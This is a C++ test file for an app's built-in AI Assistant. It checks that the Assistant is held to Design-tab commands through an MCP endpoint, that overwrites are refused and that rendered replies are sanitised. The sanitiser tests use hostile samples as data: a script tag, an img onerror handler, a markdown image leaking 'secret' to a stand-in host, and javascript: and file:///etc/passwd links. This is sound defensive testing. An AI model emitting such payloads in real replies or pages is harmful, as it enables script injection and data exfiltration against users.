// The Design tab's Assistant (GUI/CAD/Llm*): it reaches the app only through the MCP endpoint, and only by catalog commands.

#include <catch2/catch_message.hpp>
#include <catch2/catch_test_macros.hpp>

#include "mcp_test_utils.hpp"
#include "libslic3r/AppConfig.hpp"
#include "slic3r/GUI/CAD/LlmAgent.hpp"
#include "slic3r/GUI/CAD/LlmCli.hpp"
#include "slic3r/GUI/CAD/LlmApi.hpp"
#include "slic3r/GUI/CAD/LlmMcp.hpp"
#include "slic3r/GUI/CAD/LlmPrompt.hpp"
#include "slic3r/GUI/CAD/LlmRender.hpp"
#include "slic3r/GUI/CAD/LlmTurn.hpp"
#include "slic3r/GUI/CommandCatalog.hpp"
#include "slic3r/GUI/CommandTypes.hpp"
#include "slic3r/GUI/Mcp/McpHttpServer.hpp"
#include "slic3r/GUI/Mcp/McpProtocol.hpp"

#include <boost/filesystem.hpp>
#include <boost/filesystem/operations.hpp>
#include <boost/filesystem/path.hpp>

#include <cstddef>
#include <fstream>
#include <functional>
#include <memory>
#include <mutex>
#include <regex>
#include <set>
#include <string>
#include <utility>
#include <vector>

using namespace Slic3r::GUI;
using json = nlohmann::json;

namespace {

// Every snake_case word of a text that has an underscore: the command names it uses.
std::set<std::string> command_words(const std::string& text)
{
    std::set<std::string> out;
    static const std::regex word("[a-z]+(_[a-z]+)+");
    for (std::sregex_iterator it(text.begin(), text.end(), word), end; it != end; ++it) out.insert(it->str());
    return out;
}

// The app's command layer, without the app: records what reaches it.
class RecordingCaller final : public ToolCaller
{
public:
    ToolResult call(const NativeCommand& command, const json& args, const json&) override
    {
        std::lock_guard<std::mutex> lock(m_mutex);
        called.push_back(command.key);
        return ToolResult::ok(json{{"ok", true}, {"args", args}});
    }
    std::vector<std::string> called;

private:
    std::mutex m_mutex;
};

} // namespace

TEST_CASE("the Assistant's prompt names only commands the catalog has", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const std::string    prompt  = kLlmSystemPrompt;
    const auto           names   = command_words(prompt);
    REQUIRE(names.size() >= 5);
    for (const std::string& name : names) {
        INFO(name << " is in the prompt but not in the catalog");
        CHECK(catalog.lookup(name) != nullptr);
    }
    // The rule that a change is an edit lives in tool_list's description, which the prompt points to.
    CHECK(prompt.find("do not recreate it") != std::string::npos);
    for (const char* name : {"feature_describe", "design_describe", "tool_list"})
        CHECK(names.count(name) == 1);
}

TEST_CASE("the edit rule in tool_list's description names only commands the catalog has", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const std::string    text    = catalog.lookup("tool_list")->description;
    const size_t         at      = text.find("Changing a Design part");
    REQUIRE(at != std::string::npos);
    for (const std::string& name : command_words(text.substr(at, text.find("edge id.", at) + 8 - at))) {
        INFO(name << " is in the rule but not in the catalog");
        CHECK(catalog.lookup(name) != nullptr);
    }
}

TEST_CASE("the Assistant refuses a call that is not a Design command or a read", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           refusal = [&](const std::string& name, const json& args) { return llm_call_refusal(catalog, name, args); };

    CHECK(refusal("tool_list", {{"group", "Design"}}).empty());
    CHECK(refusal("tool_describe", {{"tool", "feature_edit"}}).empty());
    CHECK(refusal("tool_call", {{"tool", "design_describe"}}).empty());
    CHECK(refusal("tool_call", {{"tool", "feature_edit"}, {"args", {{"feature", 1}}}}).empty());
    CHECK(refusal("tool_call", {{"tool", "window_screenshot"}}).empty());   // outside Design but only reads
    // An unknown command is the app's to refuse, with its suggestions.
    CHECK(refusal("tool_call", {{"tool", "solid_extrud"}}).empty());

    for (const char* outside : {"plate_slice", "script_run", "project_export", "object_delete"}) {
        INFO(outside);
        CHECK(refusal("tool_call", {{"tool", outside}}).find("outside the Design tab") != std::string::npos);
    }
    CHECK_FALSE(refusal("solid_extrude", json::object()).empty());   // not one of the three tools it is given
    CHECK_FALSE(refusal("tool_call", {{"tool", "tool_call"}}).empty());
}

TEST_CASE("a turn's commands are counted as edits, creates and recreations", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           run     = [&](const std::vector<std::string>& names) {
        LlmTurnStats stats;
        for (const std::string& name : names) stats.note(catalog, name);
        return stats;
    };

    const LlmTurnStats edit = run({"design_describe", "feature_describe", "feature_edit", "design_describe"});
    CHECK(edit.calls == 4);
    CHECK(edit.reads == 3);
    CHECK(edit.edits == 1);
    CHECK(edit.wipes == 0);
    CHECK(edit.recreated == 0);

    const LlmTurnStats again = run({"design_describe", "design_new", "sketch_create", "solid_extrude", "feature_set_expression"});
    CHECK(again.wipes == 1);
    CHECK(again.creates == 2);
    CHECK(again.recreated == 2);
    CHECK(again.edits == 1);

    // A delete with nothing drawn after it is not a recreation.
    CHECK(run({"feature_delete"}).recreated == 0);
    // Creating first, then deleting, is not one either.
    CHECK(run({"solid_extrude", "feature_delete"}).recreated == 0);
}

// ToolSearch is how Claude Code loads the app's tools: the user did not ask for it and it changes nothing.
TEST_CASE("Claude Code's own ToolSearch step is not an action", "[Assistant]")
{
    const std::unique_ptr<LlmCliAgent> cli = llm_cli_agent("claude");
    std::vector<std::string>           tools;
    cli->line(R"({"type":"assistant","message":{"content":[{"type":"tool_use","name":"ToolSearch","input":{"query":"select:tool_call"}},)"
              R"({"type":"tool_use","name":"mcp__orcaslicer__tool_call","input":{"tool":"solid_extrude","args":{}}}]}})",
              [&](const LlmEvent& e) { if (e.kind == LlmEvent::Tool) tools.push_back(e.text); });
    REQUIRE(tools.size() == 1);
    CHECK(tools.front().rfind("solid_extrude", 0) == 0);
}

// A fixed grey that is lighter than another on a white pane is louder than it on a dark one: the two kinds of tool line differ only
// in how much of the theme's own text colour they keep.
TEST_CASE("a change stands out over a read-only line in a light and a dark theme", "[Assistant]")
{
    const std::string page = llm_chat_page({}, "#efeff0", "#2d2d31", "You");
    const auto        rule = [&](const std::string& selector) {
        const size_t at = page.find(selector + "{");
        REQUIRE(at != std::string::npos);
        return page.substr(at, page.find('}', at) - at);
    };
    CHECK(rule(".t").find("color:") == std::string::npos);
    CHECK(rule(".d").find("color:") == std::string::npos);
    CHECK(rule(".d").find("opacity:") != std::string::npos);
}

// A scripted turn: a stub in place of the model, the real HTTP endpoint and protocol, the real catalog, a recording command layer.
TEST_CASE("a scripted turn reaches the endpoint with catalog command names only", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    RecordingCaller      caller;
    Mcp::McpProtocol     protocol(catalog, caller, Mcp::server_info());
    const std::string    token = "assistant-test-token";
    Mcp::McpHttpServer   server(token, [&protocol](const Mcp::PostRequest& r) { return protocol.handle_post(r); });
    std::string          error;
    REQUIRE(server.start(0, error));

    // What the model "says", one reply per request: read, a call it must not make, an edit, then the answer.
    const auto call = [](const std::string& id, const json& arguments) {
        return json{{"choices", {{{"message", {{"role", "assistant"},
                                               {"content", ""},
                                               {"tool_calls", {{{"id", id}, {"type", "function"},
                                                                {"function", {{"name", "tool_call"}, {"arguments", arguments.dump()}}}}}}}}}}}}.dump();
    };
    std::vector<std::string> replies = {
        call("c1", {{"tool", "design_describe"}}),
        call("c2", {{"tool", "plate_slice"}}),
        call("c3", {{"tool", "feature_edit"}, {"args", {{"feature", 1}, {"fields", {{"distance", 15}}}}}}),
        json{{"choices", {{{"message", {{"role", "assistant"}, {"content", "Edited feature 1."}}}}}}}.dump()};
    std::vector<json> requests;

    LlmApiRequest rq;
    rq.provider   = "openai";
    rq.key        = "stub";
    rq.model      = "stub";
    rq.input.text = "make the pad 15 mm";
    rq.system     = kLlmSystemPrompt;
    rq.endpoint   = {"http://127.0.0.1:" + std::to_string(server.port()) + "/mcp", token};
    rq.catalog    = &catalog;
    rq.post       = [&](const std::string&, const std::vector<std::pair<std::string, std::string>>&, const std::string& body, std::string&) {
        requests.push_back(json::parse(body));
        REQUIRE(requests.size() <= replies.size());
        return replies[requests.size() - 1];
    };
    std::vector<LlmEvent> events;
    const std::string     failure = llm_api_run(rq, [&events](const LlmEvent& e) { events.push_back(e); }, [] { return false; }, [](std::function<void()>) {});
    server.stop();

    CHECK(failure.empty());
    // The model was offered the three discovery tools, nothing else, and the server's instructions beside our prompt.
    REQUIRE(requests.size() == 4);
    std::set<std::string> offered;
    for (const json& t : requests[0]["tools"]) offered.insert(t["function"]["name"].get<std::string>());
    CHECK(offered == std::set<std::string>{"tool_call", "tool_describe", "tool_list"});
    const std::string system = requests[0]["messages"][0]["content"];
    CHECK(system.find("do not recreate it") != std::string::npos);
    // The rule itself reaches the model with the tools: in tool_list's description.
    std::string tool_list_text;
    for (const json& t : requests[0]["tools"])
        if (t["function"]["name"] == "tool_list") tool_list_text = t["function"]["description"];
    CHECK(tool_list_text.find("Changing a Design part") != std::string::npos);

    // What reached the command layer: the read and the edit; plate_slice was refused before the endpoint.
    CHECK(caller.called == std::vector<std::string>{"design_describe", "feature_edit"});
    for (const std::string& name : caller.called) CHECK(catalog.lookup(name) != nullptr);
    const std::string refused = requests[2]["messages"].back()["content"];
    CHECK(refused.find("outside the Design tab") != std::string::npos);

    // The panel is told the commands, not the plumbing.
    std::vector<std::string> shown;
    for (const LlmEvent& e : events)
        if (e.kind == LlmEvent::Tool) shown.push_back(e.text.substr(0, e.text.find("  ")));
    CHECK(shown == std::vector<std::string>{"design_describe", "plate_slice", "feature_edit"});
    REQUIRE_FALSE(events.empty());
    CHECK(events.back().kind == LlmEvent::Result);
    CHECK(events.back().text == "Edited feature 1.");
}

// A well-formed call of a command the Assistant may run, that asks for a file to be replaced: the refusal has to see it (the call passes
// the group and read-only checks on its own).
TEST_CASE("the Assistant never replaces a file", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           refusal = [&](const std::string& tool, const json& args) { return llm_call_refusal(catalog, "tool_call", {{"tool", tool}, {"args", args}}); };

    // design_export_step is a Design command, window_screenshot only reads: both are allowed, and both can replace a file.
    CHECK(refusal("design_export_step", {{"path", "part.step"}}).empty());
    CHECK(refusal("window_screenshot", {{"target", "canvas"}, {"save_path", "view.png"}}).empty());
    CHECK(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", false}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", true}}).empty());
    CHECK_FALSE(refusal("window_screenshot", {{"target", "canvas"}, {"save_path", "view.png"}, {"overwrite", true}}).empty());
    // Not only the boolean: a model may write it as text or a number.
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", "true"}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", 1}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"on_conflict", "overwrite"}}).empty());
}

// What the model writes reaches a web view: it must not be able to run script or fetch anything on its own.
TEST_CASE("a reply is shown without raw HTML and under a policy that loads nothing", "[Assistant]")
{
    const std::string hostile = "Done.\n\n<script>window.x = 1</script>\n\n<img src=\"https://host.invalid/?q=1\" onerror=\"x()\">\n\n"
                                "![](https://host.invalid/?q=secret)\n\n<b>bold</b> and **markdown**";
    const std::string page    = llm_chat_page({{hostile, LlmLineKind::Reply}, {"<script>y</script>", LlmLineKind::Tool}, {"<i>you</i>", LlmLineKind::User}},
                                              "#000", "#fff", "You");
    CHECK(page.find("<script") == std::string::npos);
    CHECK(page.find("<img src=\"https://host.invalid/?q=1\"") == std::string::npos);   // raw HTML is text
    CHECK(page.find("&lt;script&gt;window.x") != std::string::npos);
    CHECK(page.find("<strong>markdown</strong>") != std::string::npos);                // markdown still renders
    // The policy is in the head, and the markdown image (which is not raw HTML) is the one thing it has to stop.
    const std::string policy = std::string("http-equiv=\"Content-Security-Policy\" content=\"") + kLlmPagePolicy + "\"";
    CHECK(page.find(policy) != std::string::npos);
    CHECK(std::string(kLlmPagePolicy) == "default-src 'none'; style-src 'unsafe-inline'; img-src data:");
    CHECK(page.find("<style>") != std::string::npos);
    CHECK(page.find("&lt;i&gt;you&lt;/i&gt;") != std::string::npos);
}

TEST_CASE("only the web and mail links of a reply lead anywhere", "[Assistant]")
{
    const std::string html = llm_markdown_html("[a](https://x.org/p) [b](http://x.org) [c](mailto:a@x.org) [d](file:///etc/passwd) "
                                               "[e](javascript:alert(1)) [f](data:text/html,x) <vbscript:x> [g](HTTPS://X.ORG) [h](//host/x)");
    CHECK(html.find("href=\"https://x.org/p\"") != std::string::npos);
    CHECK(html.find("href=\"http://x.org\"") != std::string::npos);
    CHECK(html.find("href=\"mailto:a@x.org\"") != std::string::npos);
    CHECK(html.find("href=\"HTTPS://X.ORG\"") != std::string::npos);
    CHECK(html.find("href=\"#\">d</a>") != std::string::npos);
    for (const char* bad : {"href=\"file:", "href=\"javascript:", "href=\"data:", "href=\"vbscript:", "href=\"//"})
        CHECK(html.find(bad) == std::string::npos);
}

// An API agent has no Read tool, so it is handed the files; where the path is from must not matter (a Windows one has no '/').
TEST_CASE("an API agent is given the attachments as data, whatever system the paths are from", "[Assistant]")
{
    const boost::filesystem::path note = boost::filesystem::temp_directory_path() / boost::filesystem::unique_path("orca-llm-test-%%%%.txt");
    { std::ofstream(note.string()) << "the hole is 6 mm"; }

    LlmTurnInput input;
    input.text  = "Make it like this";
    input.files = {"C:\\Users\\sam\\parts\\bracket.STEP", "C:\\Users\\sam\\notes\\missing.txt", "/home/sam/other.step", note.string()};
    LlmApiAttachments att;
    const std::string text = llm_api_prompt(input, att);
    boost::filesystem::remove(note);

    // The CAD files keep their paths, to the letter: the app reads them itself.
    CHECK(att.cad == std::vector<std::string>{"C:\\Users\\sam\\parts\\bracket.STEP", "/home/sam/other.step"});
    CHECK(text.find("CAD files to import with design_import_step") != std::string::npos);
    CHECK(text.find("- C:\\Users\\sam\\parts\\bracket.STEP") != std::string::npos);
    // A text file that is there is read, a missing one is left out, and nothing of the prompt's own wording is looked for in the text.
    CHECK(text.find("the hole is 6 mm") != std::string::npos);
    CHECK(text.find("missing.txt") == std::string::npos);
    CHECK(text.rfind("Make it like this", 0) == 0);
    // The CLI agents are told the same paths as text.
    const std::string cli = llm_cli_prompt(input);
    CHECK(cli.find("- C:\\Users\\sam\\parts\\bracket.STEP") != std::string::npos);
    CHECK(llm_cli_prompt({"x", {}, true}).find("window_screenshot") != std::string::npos);
    CHECK(llm_cli_prompt({"x", {}, false}).find("window_screenshot") == std::string::npos);
}

// What each CLI says is read by its own agent object, without the CLI.
TEST_CASE("each CLI agent reads its own output", "[Assistant]")
{
    const auto run = [](const std::string& id, const std::vector<std::string>& lines, bool cancelled = false) {
        std::vector<LlmEvent> events;
        const auto            emit  = [&events](const LlmEvent& e) { events.push_back(e); };
        auto                  agent = llm_cli_agent(id);
        REQUIRE(agent != nullptr);
        for (const std::string& l : lines) agent->line(l, emit);
        agent->finish(cancelled, emit);
        return std::make_pair(events, agent->replied());
    };

    const auto claude = run("claude", {R"({"type":"assistant","message":{"content":[{"type":"text","text":"Looking."},{"type":"tool_use","name":"mcp__orcaslicer__tool_call","input":{"tool":"design_describe"}}]}})",
                                       "not json", R"({"type":"result","result":"Done.","session_id":"s1","is_error":false})"});
    REQUIRE(claude.first.size() == 3);
    CHECK(claude.first[0].kind == LlmEvent::Text);
    CHECK(claude.first[1].kind == LlmEvent::Tool);
    CHECK(claude.first[1].text.rfind("design_describe", 0) == 0);
    CHECK(claude.first[2].kind == LlmEvent::Result);
    CHECK(claude.first[2].session_id == "s1");
    CHECK(claude.second);

    const auto opencode = run("opencode", {R"({"type":"text","sessionID":"ses_1","part":{"text":"First"}})", R"({"type":"text","sessionID":"ses_1","part":{"text":"Final answer"}})"});
    REQUIRE_FALSE(opencode.first.empty());
    CHECK(opencode.first.back().kind == LlmEvent::Result);
    CHECK(opencode.first.back().text == "Final answer");
    CHECK(opencode.first.back().session_id == "ses_1");
    CHECK(opencode.second);
    CHECK_FALSE(run("opencode", {R"({"type":"text","sessionID":"ses_1","part":{"text":"Final"}})"}, true).second);   // stopped: no reply

    const auto codex = run("codex", {R"({"type":"item.started","item":{"type":"mcp_tool_call","tool":"tool_call","arguments":{"tool":"feature_edit"}}})",
                                     R"({"type":"item.completed","item":{"type":"agent_message","text":"Edited."}})"});
    REQUIRE(codex.first.size() == 3);
    CHECK(codex.first[0].kind == LlmEvent::Tool);
    CHECK(codex.first[2].text == "Edited.");

    const auto agy = run("agy", {"The answer", "on two lines"});
    REQUIRE(agy.first.size() == 2);
    CHECK(agy.first[1].text == "The answer\non two lines\n");
    CHECK(llm_cli_agent("anthropic") == nullptr);
    CHECK(llm_cli_agent("agy")->failure("... required the \"run_command\" tool ...", 1).find("run_command") != std::string::npos);
}

// agy and Codex keep their conversation in a private folder of the temp folder; the app removes it, and only that.
TEST_CASE("a CLI conversation's private folder is removed, and nothing else", "[Assistant]")
{
    namespace fs = boost::filesystem;
    const fs::path mine  = fs::temp_directory_path() / fs::unique_path("orca-llm-%%%%-%%%%.agy");
    const fs::path other = fs::temp_directory_path() / fs::unique_path("orca-other-%%%%-%%%%.agy");
    fs::create_directories(mine / "ws");
    fs::create_directories(other);
    CHECK(llm_cli_forget(mine.string()));
    CHECK_FALSE(fs::exists(mine));
    CHECK_FALSE(llm_cli_forget(other.string()));   // not a folder this app made
    CHECK(fs::exists(other));
    CHECK_FALSE(llm_cli_forget("/"));
    CHECK_FALSE(llm_cli_forget(""));
    fs::remove_all(other);
}

// A model name for one agent is not one for another.
TEST_CASE("the agent settings are kept for each agent, and the old ones move to the agent that had them", "[Assistant]")
{
    Slic3r::AppConfig cfg;
    cfg.set("llm_agent", "opencode");
    cfg.set("llm_model", "anthropic/claude-sonnet");   // written before the settings were kept for each agent
    cfg.set("llm_cli_args", "--flag");
    llm_settings_migrate(cfg);
    CHECK(llm_setting(cfg, "llm_model") == "anthropic/claude-sonnet");
    CHECK(llm_setting(cfg, "llm_cli_args") == "--flag");
    CHECK(cfg.get("llm_model").empty());

    cfg.set("llm_agent", "anthropic");
    CHECK(llm_setting(cfg, "llm_model").empty());   // the API agent does not inherit opencode's model
    llm_setting_set(cfg, "llm_model", "claude-sonnet-5-5");
    cfg.set("llm_agent", "opencode");
    CHECK(llm_setting(cfg, "llm_model") == "anthropic/claude-sonnet");
    CHECK(llm_setting_key("llm_model", "opencode") == "llm_model.opencode");

    // Once: a second call does not move anything again.
    cfg.set("llm_model", "stale");
    llm_settings_migrate(cfg);
    CHECK(llm_setting(cfg, "llm_model") == "anthropic/claude-sonnet");
}

// The rule is the endpoint's: a connection with the Assistant's token is held to llm_call_refusal() although the client sends the call
// itself, as the bridge of a CLI agent does, with no check of its own.
TEST_CASE("the endpoint holds the Assistant's connection to the call rule", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    RecordingCaller      caller;
    Mcp::McpProtocol     protocol(catalog, caller, Mcp::server_info());
    protocol.set_scope_guard(Mcp::kAssistantScope, [&catalog](const std::string& name, const json& args) { return llm_call_refusal(catalog, name, args); });
    const std::string  install_token   = "install-test-token";
    const std::string  assistant_token = "assistant-test-token";
    Mcp::McpHttpServer server(install_token, [&protocol](const Mcp::PostRequest& r) { return protocol.handle_post(r); }, {}, assistant_token);
    std::string        error;
    REQUIRE(server.start(0, error));
    const std::string url = "http://127.0.0.1:" + std::to_string(server.port()) + "/mcp";

    int        id   = 0;
    const auto post = [&](const std::string& token, const json& params, std::string& err) {
        const json body = {{"jsonrpc", "2.0"}, {"id", ++id}, {"method", "tools/call"}, {"params", params}};
        return json::parse(llm_http_post(url, {{"Authorization", "Bearer " + token}}, body.dump(), [](std::function<void()>) {}, err), nullptr, false);
    };
    const auto tool_call = [](const std::string& tool, const json& args = json::object()) {
        return json{{"name", "tool_call"}, {"arguments", {{"tool", tool}, {"args", args}}}};
    };
    const auto text_of = [](const json& reply) { return reply["result"]["content"][0].value("text", ""); };
    std::string err;

    // A well-formed call of a command outside the Design tab that changes things: refused for the Assistant, run for the install.
    json refused = post(assistant_token, tool_call("plate_slice"), err);
    REQUIRE(err.empty());
    CHECK(refused["result"].value("isError", false));
    CHECK(text_of(refused).find("outside the Design tab") != std::string::npos);
    CHECK(caller.called.empty());
    json plain = post(install_token, tool_call("plate_slice"), err);
    CHECK_FALSE(plain["result"].value("isError", false));
    CHECK(caller.called == std::vector<std::string>{"plate_slice"});

    // A file that would be replaced, and a tool the Assistant is not given (a command called by its own name, not through tool_call).
    caller.called.clear();
    CHECK(post(assistant_token, tool_call("design_export_step", {{"path", "a.step"}, {"overwrite", true}}), err)["result"].value("isError", false));
    CHECK(post(assistant_token, {{"name", "plate_slice"}, {"arguments", json::object()}}, err)["result"].value("isError", false));
    CHECK(caller.called.empty());

    // What it may do still reaches the command layer.
    json allowed = post(assistant_token, tool_call("design_describe"), err);
    CHECK_FALSE(allowed["result"].value("isError", false));
    CHECK(caller.called == std::vector<std::string>{"design_describe"});

    // A token that is neither is not let in.
    err.clear();
    post("not-a-token", tool_call("design_describe"), err);
    CHECK(err.find("401") != std::string::npos);
    server.stop();
}
